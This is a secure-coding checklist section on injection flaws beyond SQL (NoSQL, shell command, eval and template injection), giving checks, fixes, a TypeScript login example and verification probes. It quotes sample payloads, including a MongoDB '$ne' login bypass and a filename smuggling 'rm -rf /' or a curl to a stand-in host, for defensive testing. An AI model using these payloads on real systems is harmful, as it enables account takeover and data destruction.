# 23. Injection beyond SQL (NoSQL, command, code, templates)

**Plain words:** SQL injection (§7) is only one flavor. The same bug — user text being treated as instructions — exists in NoSQL queries, shell commands, `eval`, template engines, and LDAP/XPath queries.

**How an attacker uses it:**
- **NoSQL injection:** sends `{"email": {"$ne": null}, "password": {"$ne": null}}` to a MongoDB login; the query matches the first user and logs them in without a password. Firestore/Realtime Database equivalents abuse unsanitized query objects and operators.
- **Command injection:** a filename like `x.png; rm -rf /` or `$(curl evil.example)` reaches `exec`, `spawn` with `shell: true`, or a Python `os.system` call.
- **Code injection:** user input reaches `eval`, `new Function`, `vm` without isolation, or a template engine that evaluates expressions (`{{7*7}}` returning `49` means server-side template injection).
- **LDAP/XPath injection:** crafted input changes who a directory or XML query matches.

**Check:** Search for `exec`, `execSync`, `spawn`, `shell: true`, `os.system`, `subprocess` with `shell=True`, `eval(`, `new Function`, `vm.runIn`, template rendering of user strings, `$where`, and any place a request body object is passed straight into a database query (`find(req.body)`, `findOne({ email: req.body.email })` without type checks).

**Fix:**
- Validate types first (§6): an email field must be a string matching an email shape before it touches a query. Reject objects/arrays where a scalar is expected — this alone kills most NoSQL operator injection.
- Build queries with explicit fields and operators you chose, never by spreading user input: `findOne({ email: String(email) })`, and use your ODM's parameterization/sanitization.
- Never run shell commands with user input. Use library APIs instead of shelling out; if a command is unavoidable, use argument arrays without a shell (`execFile(cmd, [arg])`), and allowlist values.
- Never `eval` user input or render user text as a template. Templates are code you wrote; user data goes in as escaped variables only.
- Least privilege: the app's database/OS account should not be able to do catastrophic things even if injection happens.

```ts
// ❌ Operator injection: email can be {"$ne": null}
const user = await db.users.findOne({ email: req.body.email, password: req.body.password });

// ✅ Types enforced, fields explicit, password checked against the hash
const { email, password } = loginSchema.parse(req.body); // both must be strings
const user = await db.users.findOne({ email });
if (!user || !(await verifyPassword(password, user.passwordHash))) return deny();
```

**Verify:** Send operator objects (`{"$gt": ""}`), shell metacharacters (`;`, `&&`, `$(...)`, backticks) in filenames/fields, and `{{7*7}}` in text fields. All must be rejected or treated as plain data — no login, no command output, no `49`.
**Skip if:** No database queries, shell commands, eval, or templates exist — still record the searches you ran.
